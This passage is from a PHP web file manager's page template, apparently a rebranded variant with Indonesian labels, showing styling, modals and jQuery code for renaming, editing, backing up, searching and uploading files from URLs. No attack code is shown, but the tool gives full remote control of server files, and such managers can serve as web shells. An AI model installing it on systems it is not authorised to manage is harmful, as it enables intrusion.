i.fa.fa-file-archive-o{color:inherit}i.fa.fa-css3{color:#f36fa0}i.fa.fa-file-code-o,i.go-back{color:#007bff}i.fa.fa-code{color:#cc4b4c}i.fa.fa-file-text-o{color:#0096e6}i.fa.fa-html5{color:#d75e72}i.fa.fa-file-excel-o{color:#09c55d}i.fa.fa-file-powerpoint-o{color:#f6712e}i.go-back{font-size:1.2em}.main-nav{padding:.2rem 1rem;box-shadow:0 4px 5px 0 rgba(0,0,0,.14),0 1px 10px 0 rgba(0,0,0,.12),0 2px 4px -1px rgba(0,0,0,.2)}table.dataTable thead .sorting{background-image:url('data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAABMAAAATCAQAAADYWf5HAAAAkElEQVQoz7XQMQ5AQBCF4dWQSJxC5wwax1Cq1e7BAdxD5SL+Tq/QCM1oNiJidwox0355mXnG/DrEtIQ6azioNZQxI0ykPhTQIwhCR+BmBYtlK7kLJYwWCcJA9M4qdrZrd8pPjZWPtOqdRQy320YSV17OatFC4euts6z39GYMKRPCTKY9UnPQ6P+GtMRfGtPnBCiqhAeJPmkqAAAAAElFTkSuQmCC')}table.dataTable thead .sorting_asc{background-image:url('data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAABMAAAATCAYAAAByUDbMAAAAZ0lEQVQ4y2NgGLKgquEuFxBPAGI2ahhWCsS/gDibUoO0gPgxEP8H4ttArEyuQYxAPBdqEAxPBImTY5gjEL9DM+wTENuQahAvEO9DMwiGdwAxOymGJQLxTyD+jgWDxCMZRsEoGAVoAADeemwtPcZI2wAAAABJRU5ErkJggg==')}table.dataTable thead .sorting_desc{background-image:url('data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAABMAAAATCAYAAAByUDbMAAAAZUlEQVQ4y2NgGAWjYBSggaqGu5FA/BOIv2PBIPFEUgxjB+IdQPwfC94HxLykus4GiD+hGfQOiB3J8SojEE9EM2wuSJzcsFMG4ttQgx4DsRalkZENxL+AuJQaMcsGxBOAmGvopk8AVz1sLZgg0bsAAAAASUVORK5CYII=')}table.dataTable thead tr:first-child th.custom-checkbox-header:first-child{background-image:none}.app-v-title{font-size:24px;font-weight:300;letter-spacing:-.5px;text-transform:uppercase}hr.custom-hr{border-top:1px dashed #8c8b8b;border-bottom:1px dashed #fff}#snackbar{visibility:hidden;min-width:250px;margin-left:-125px;background-color:#333;color:#fff;border-radius:2px;padding:16px;position:fixed;z-index:1;left:50%;bottom:30px;font-size:17px}#snackbar.show{visibility:visible;-webkit-animation:.5s fadein,.5s 2.5s fadeout;animation:.5s fadein,.5s 2.5s fadeout}@-webkit-keyframes fadein{from{bottom:0;opacity:0}to{bottom:30px;opacity:1}}@keyframes fadein{from{bottom:0;opacity:0}to{bottom:30px;opacity:1}}@-webkit-keyframes fadeout{from{bottom:30px;opacity:1}to{bottom:0;opacity:0}}@keyframes fadeout{from{bottom:30px;opacity:1}to{bottom:0;opacity:0}}#main-table span.badge{border-bottom:2px solid #f8f9fa}#main-table span.badge:first-child{border-color:#df4227}#main-table span.badge:nth-child(2){border-color:#f8b600}#main-table span.badge:nth-child(3){border-color:#00bd60}#main-table span.badge:nth-child(4){border-color:#4581ff}#main-table span.badge:nth-child(5){border-color:#ac68fc}#main-table span.badge:nth-child(6){border-color:#45c3d2}@media only screen and(min-device-width:768px) and(max-device-width:1024px) and(orientation:landscape) and(-webkit-min-device-pixel-ratio:2){.navbar-collapse .col-xs-6{padding:0}}.btn.active.focus,.btn.active:focus,.btn.focus,.btn.focus:active,.btn:active:focus,.btn:focus{outline:0!important;outline-offset:0!important;background-image:none!important;-webkit-box-shadow:none!important;box-shadow:none!important}.lds-facebook{display:none;position:relative;width:64px;height:64px}.lds-facebook div,.lds-facebook.show-me{display:inline-block}.lds-facebook div{position:absolute;left:6px;width:13px;background:#007bff;animation:1.2s cubic-bezier(0,.5,.5,1) infinite lds-facebook}.lds-facebook div:first-child{left:6px;animation-delay:-.24s}.lds-facebook div:nth-child(2){left:26px;animation-delay:-.12s}.lds-facebook div:nth-child(3){left:45px;animation-delay:0s}@keyframes lds-facebook{0%{top:6px;height:51px}100%,50%{top:19px;height:26px}}ul#search-wrapper{padding-left:0;border:1px solid #ecececcc}ul#search-wrapper li{list-style:none;padding:5px;border-bottom:1px solid #ecececcc}ul#search-wrapper li:nth-child(odd){background:#f9f9f9cc}.c-preview-img{max-width:300px}.border-radius-0{border-radius:0}.float-right{float:right}.table-hover>tbody>tr:hover>td:first-child{border-left:1px solid #1b77fd}#main-table tr.even{background-color:#f8f9fa}.filename>a>i{margin-right:3px}.fs-7{font-size:14px}</style>
<?php if(x_THEME=="dark"): ?><style>:root{--bs-bg-opacity:1;--bg-color:#f3daa6;--bs-dark-rgb:28,36,41!important;--bs-bg-opacity:1}body.theme-dark{background-image:linear-gradient(90deg,#1c2429,#263238);color:#cfd8dc}.list-group .list-group-item{background:#343a40}.break-word,.navbar-nav .dropdown-toggle,.theme-dark .navbar-nav i{color:#cfd8dc}#main-table .filename a,a,a:active,a:hover,a:visited,i.fa.fa-folder-o,i.go-back{color:var(--bg-color)}ul#search-wrapper li:nth-child(odd){background:#212a2f}.theme-dark .btn-outline-primary{color:#b8e59c;border-color:#b8e59c}.theme-dark .btn-outline-primary:active,.theme-dark .btn-outline-primary:hover{background-color:#2d4121}.theme-dark input.form-control{background-color:#101518;color:#cfd8dc}.theme-dark .dropzone{background:0 0}.theme-dark .inline-actions>a>i{background:#79755e}.theme-dark .text-white{color:#cfd8dc!important}.table-bordered th,.theme-dark .table-bordered td{border-color:#343434}.theme-dark .table-bordered td .custom-control-input,.theme-dark .table-bordered th .custom-control-input{opacity:.678}.message{background-color:#212529}form.dropzone{border-color:#79755e}</style><?php endif;?></head><body class="<?php echo(x_THEME=="dark") ? 'theme-dark' : '';?> <?php echo $isStickyNavBar;?>"><div id="wrapper" class="container-fluid"><div class="modal fade" id="createNewItem" tabindex="-1" role="dialog" data-bs-backdrop="static" data-bs-keyboard="false" aria-labelledby="newItemModalLabel" aria-hidden="true" data-bs-theme="<?php echo x_THEME;?>"><div class="modal-dialog" role="document"><form class="modal-content" method="post"><div class="modal-header"><h5 class="modal-title" id="newItemModalLabel"><i class="fa fa-plus-square fa-fw"></i><?php echo 'Buat Item Baru' ?></h5><button type="button" class="btn-close" data-bs-dismiss="modal" aria-label="Close"></button></div><div class="modal-body"><p><strong><?php echo 'Tipe Item' ?> </strong></p><div class="form-check form-check-inline"><input class="form-check-input" type="radio" name="newfile" id="customRadioInline1" value="file"><label class="form-check-label" for="customRadioInline1"><?php echo 'Berkas' ?></label></div><div class="form-check form-check-inline"><input class="form-check-input" type="radio" name="newfile" id="customRadioInline2" value="folder" checked><label class="form-check-label" for="customRadioInline2"><?php echo 'Folder' ?></label></div><p class="mt-3"><label for="newfilename"><?php echo 'Nama Item' ?> </label></p><input type="text" name="newfilename" id="newfilename" value="" class="form-control" placeholder="<?php echo 'Enter here...' ?>" required></div><div class="modal-footer"><input type="hidden" name="token" value="<?php echo $_SESSION['token'];?>"><button type="button" class="btn btn-outline-primary" data-bs-dismiss="modal"><i class="fa fa-times-circle"></i> <?php echo 'Batal' ?></button><button type="submit" class="btn btn-success"><i class="fa fa-check-circle"></i> <?php echo 'Buat Sekarang' ?></button></div></form></div></div><div class="modal fade" id="searchModal" tabindex="-1" role="dialog" aria-labelledby="searchModalLabel" aria-hidden="true" data-bs-theme="<?php echo x_THEME;?>"><div class="modal-dialog modal-lg" role="document"><div class="modal-content"><div class="modal-header"><h5 class="modal-title col-10" id="searchModalLabel"><div class="input-group mb-3"><input type="text" class="form-control" placeholder="<?php echo 'Cari' ?> <?php echo 'berkas' ?>" aria-label="<?php echo 'Cari' ?>" aria-describedby="search-addon3" id="advanced-search" autofocus required><span class="input-group-text" id="search-addon3"><i class="fa fa-search"></i></span></div></h5><button type="button" class="btn-close" data-bs-dismiss="modal" aria-label="Close"></button></div><div class="modal-body"><form action="" method="post"><div class="lds-facebook"><div></div><div></div><div></div></div><ul id="search-wrapper"><p class="m-2"><?php echo 'Cari berkas di dalam folder dan subfolder...' ?></p></ul></form></div></div></div></div><div class="modal modal-alert" data-bs-backdrop="static" data-bs-keyboard="false" tabindex="-1" role="dialog" id="renameDialog" data-bs-theme="<?php echo x_THEME;?>"><div class="modal-dialog" role="document"><form class="modal-content rounded-3 shadow" method="post" autocomplete="off"><div class="modal-body p-4 text-center"><h5 class="mb-3"><?php echo 'Apakah Anda yakin ingin mengubah nama?' ?></h5><p class="mb-1"><input type="text" name="rename_to" id="js-rename-to" class="form-control" placeholder="<?php echo 'Enter new file name' ?>" required><input type="hidden" name="token" value="<?php echo $_SESSION['token'];?>"><input type="hidden" name="rename_from" id="js-rename-from"></p></div><div class="modal-footer flex-nowrap p-0"><button type="button" class="btn btn-lg btn-link fs-6 text-decoration-none col-6 m-0 rounded-0 border-end" data-bs-dismiss="modal"><?php echo 'Batal' ?></button><button type="submit" class="btn btn-lg btn-link fs-6 text-decoration-none col-6 m-0 rounded-0"><strong><?php echo 'Okay' ?></strong></button></div></form></div></div><script type="text/html" id="js-tpl-confirm"><div class="modal modal-alert confirmDialog" data-bs-backdrop="static" data-bs-keyboard="false" tabindex="-1" role="dialog" id="confirmDialog-<%this.id%>" data-bs-theme="<?php echo x_THEME;?>"><div class="modal-dialog" role="document"><form class="modal-content rounded-3 shadow" method="post" autocomplete="off" action="<%this.action%>"><div class="modal-body p-4 text-center"><h5 class="mb-2"><?php echo 'Apakah Anda yakin ingin' ?> <%this.title%> ?</h5><p class="mb-1"><%this.content%></p></div><div class="modal-footer flex-nowrap p-0"><button type="button" class="btn btn-lg btn-link fs-6 text-decoration-none col-6 m-0 rounded-0 border-end" data-bs-dismiss="modal"><?php echo 'Batal' ?></button><input type="hidden" name="token" value="<?php echo $_SESSION['token'];?>"><button type="submit" class="btn btn-lg btn-link fs-6 text-decoration-none col-6 m-0 rounded-0" data-bs-dismiss="modal"><strong><?php echo 'Okay' ?></strong></button></div></form></div></div></script><?php }function x_show_footer(){global $ext_language;?></div><?php print_external('js-jquery');?><?php print_external('js-bootstrap');?><?php print_external('js-jquery-datatables');?><?php if(x_USE_HIGHLIGHTJS && isset($_GET['view'])): ?><?php print_external('js-highlightjs');?><script>hljs.highlightAll();
var isHighlightingEnabled=true;
</script><?php endif;?>
<script>function template(html,options){var re=/<\%([^\%>]+)?\%>/g,reExp=/(^( )?(if|for|else|switch|case|break|{|}))(.*)?/g,code='var r=[];\n',cursor=0,match;
var add=function(line,js){js?(code+=line.match(reExp)?line+'\n':'r.push('+line+');\n'):(code+=line!=''?'r.push("'+line.replace(/"/g,'\\"')+'");\n':'');
return add};
while(match=re.exec(html)){add(html.slice(cursor,match.index))(match[1],!0);
cursor=match.index+match[0].length}add(html.substr(cursor,html.length-cursor));
code+='return r.join("");';
return new Function(code.replace(/[\r\t\n]/g,'')).apply(options)}function rename(e,t){if(t){$("#js-rename-from").val(t);
$("#js-rename-to").val(t);
$("#renameDialog").modal('show');}}function change_checkboxes(e,t){for(var n=e.length - 1;n >= 0;
n--) e[n].checked="boolean"==typeof t ? t : !e[n].checked }function get_checkboxes(){for(var e=document.getElementsByName("file[]"),t=[],n=e.length - 1;
n >= 0;n--)(e[n].type="checkbox") && t.push(e[n]);
return t }function select_all(){change_checkboxes(get_checkboxes(),!0) }function unselect_all(){change_checkboxes(get_checkboxes(),!1) }function invert_all(){change_checkboxes(get_checkboxes()) }function checkbox_toggle(){var e=get_checkboxes();
e.push(this),change_checkboxes(e) }function backup(e,t){var n=new XMLHttpRequest,a="path=" + e + "&file=" + t + "&token=" + window.csrf + "&type=backup&ajax=true";
return n.open("POST","",!0),n.setRequestHeader("Content-type","application/x-www-form-urlencoded"),n.onreadystatechange=function(){4==n.readyState && 200==n.status && toast(n.responseText) },n.send(a),!1 }function toast(txt){var x=document.getElementById("snackbar");
x.innerHTML=txt;x.className="show";
setTimeout(function(){x.className=x.className.replace("show","");},3000);}function edit_save(e,t){var n="ace"==t ? editor.getSession().getValue() : document.getElementById("normal-editor").value;
if(typeof n !== 'undefined' && n !== null){if(true){var data={ ajax: true,content: n,type: 'save',token: window.csrf };
$.ajax({ type: "POST",url: window.location,data: JSON.stringify(data),contentType: "application/json; charset=utf-8",success: function(mes){toast("<?php echo 'Berhasil Disimpan';?>");
window.onbeforeunload=function(){return }},failure: function(mes){toast("<?php echo 'Error: try again';?>");},error: function(mes){toast(`<p style="background-color:red">${mes.responseText}</p>`);}});}else{var a=document.createElement("form");
a.setAttribute("method","POST"),a.setAttribute("action","");var o=document.createElement("textarea");
o.setAttribute("type","textarea"),o.setAttribute("name","savedata");let cx=document.createElement("input");
cx.setAttribute("type","hidden");cx.setAttribute("name","token");cx.setAttribute("value",window.csrf);
var c=document.createTextNode(n);
o.appendChild(c),a.appendChild(o),a.appendChild(cx),document.body.appendChild(a),a.submit() }}}function show_new_pwd(){$(".js-new-pwd").toggleClass('hidden');}function save_settings($this){let form=$($this);
$.ajax({ type: form.attr('method'),url: form.attr('action'),data: form.serialize() + "&token=" + window.csrf + "&ajax=" + true,success: function(data){if(data){window.location.reload();}}});
return false;}function new_password_hash($this){let form=$($this),$pwd=$("#js-pwd-result");$pwd.val('');
$.ajax({ type: form.attr('method'),url: form.attr('action'),data: form.serialize() + "&token=" + window.csrf + "&ajax=" + true,success: function(data){if(data){$pwd.val(data);}}});
return false;}function upload_from_url($this){let form=$($this),resultWrapper=$("div#js-url-upload__list");
$.ajax({ type: form.attr('method'),url: form.attr('action'),data: form.serialize() + "&token=" + window.csrf + "&ajax=" + true,beforeSend: function(){form.find("input[name=uploadurl]").attr("disabled","disabled");
form.find("button").hide();
form.find(".lds-facebook").addClass('show-me');},success: function(data){if(data){data=JSON.parse(data);
if(data.done){resultWrapper.append('<div class="alert alert-success row"><?php echo 'Uploaded Successful';?>: ' + data.done.name + '</div>');
form.find("input[name=uploadurl]").val('');}else if(data['fail']){resultWrapper.append('<div class="alert alert-danger row"><?php echo 'Error';?>: ' + data.fail.message + '</div>');}form.find("input[name=uploadurl]").removeAttr("disabled");
form.find("button").show();
form.find(".lds-facebook").removeClass('show-me');}},error: function(xhr){form.find("input[name=uploadurl]").removeAttr("disabled");
form.find("button").show();form.find(".lds-facebook").removeClass('show-me');
console.error(xhr);}});
return false;}function search_template(data){var response="";
$.each(data,function(key,val){response += `<li><a href="?p=${val.path}&view=${val.name}">${val.path}/${val.name}</a></li>`;});
return response;}function x_search(){var searchTxt=$("input#advanced-search").val(),searchWrapper=$("ul#search-wrapper"),path=$("#js-search-modal").attr("href"),_html="",$loader=$("div.lds-facebook");
if(!!searchTxt && searchTxt.length > 2 && path){var data={ ajax: true,content: searchTxt,path: path,type: 'search',token: window.csrf };
$.ajax({ type: "POST",url: window.location,data: data,beforeSend: function(){searchWrapper.html('');
$loader.addClass('show-me');},success: function(data){$loader.removeClass('show-me');
data=JSON.parse(data);if(data && data.length){_html=search_template(data);
searchWrapper.html(_html);}else{searchWrapper.html('<p class="m-2"><?php echo 'No result found!';?><p>');}},error: function(xhr){$loader.removeClass('show-me');
searchWrapper.html('<p class="m-2"><?php echo 'ERROR: Try again later!';?></p>');},failure: function(mes){$loader.removeClass('show-me');
searchWrapper.html('<p class="m-2"><?php echo 'ERROR: Try again later!';?></p>');}});}else{searchWrapper.html("<?php echo 'OOPS: minimum 3 characters required!';?>");}}function confirmDialog(e,id=0,title="Action",content="",action=null){e.preventDefault();
const tplObj={ id,title,content: decodeURIComponent(content.replace(/\+/g,' ')),action };
let tpl=$("#js-tpl-confirm").html();$(".modal.confirmDialog").remove();
$('#wrapper').append(template(tpl,tplObj));
const $confirmDialog=$("#confirmDialog-" + tplObj.id);$confirmDialog.modal('show');
return false;}! function(s){s.previewImage=function(e){var o=s(document),t=".previewImage",a=s.extend({ xOffset: 20,yOffset: -20,fadeIn: "fast",css:{padding: "5px",border: "1px solid #cccccc","background-color": "#fff" },eventSelector: "[data-preview-image]",dataKey: "previewImage",overlayId: "preview-image-plugin-overlay" },e);
return o.off(t),o.on("mouseover" + t,a.eventSelector,function(e){s("p#" + a.overlayId).remove();
var o=s("<p>").attr("id",a.overlayId).css("position","absolute").css("display","none").append(s('<img class="c-preview-img">').attr("src",s(this).data(a.dataKey)));
a.css && o.css(a.css),s("body").append(o),o.css("top",e.pageY + a.yOffset + "px").css("left",e.pageX + a.xOffset + "px").fadeIn(a.fadeIn) }),o.on("mouseout" + t,a.eventSelector,function(){s("#" + a.overlayId).remove() }),o.on("mousemove" + t,a.eventSelector,function(e){s("#" + a.overlayId).css("top",e.pageY + a.yOffset + "px").css("left",e.pageX + a.xOffset + "px") }),this },s.previewImage() }(jQuery);
$(document).ready(function(){var $table=$('#main-table'),tableLng=$table.find('th').length,_targets=(tableLng && tableLng==7) ? [0,4,5,6] : tableLng==5 ? [0,4] : [3];
mainTable=$('#main-table').DataTable({ dom: 't',paging: false,info: false,order: [],columnDefs: [{ targets: _targets,orderable: false }] });
$('#search-addon').on('keyup',function(){mainTable.search(this.value).draw();});
$("input#advanced-search").on('keyup',function(e){if(e.keyCode===13){x_search();}});
$('#search-addon3').on('click',function(){x_search();});
$(".fm-upload-wrapper .card-header-tabs").on("click",'a',function(e){e.preventDefault();
let target=$(this).data('target');$(".fm-upload-wrapper .card-header-tabs a").removeClass('active');
$(this).addClass('active');$(".fm-upload-wrapper .card-tabs-container").addClass('hidden');$(target).removeClass('hidden');});});
</script><div id="snackbar"></div></body></html><?php }?>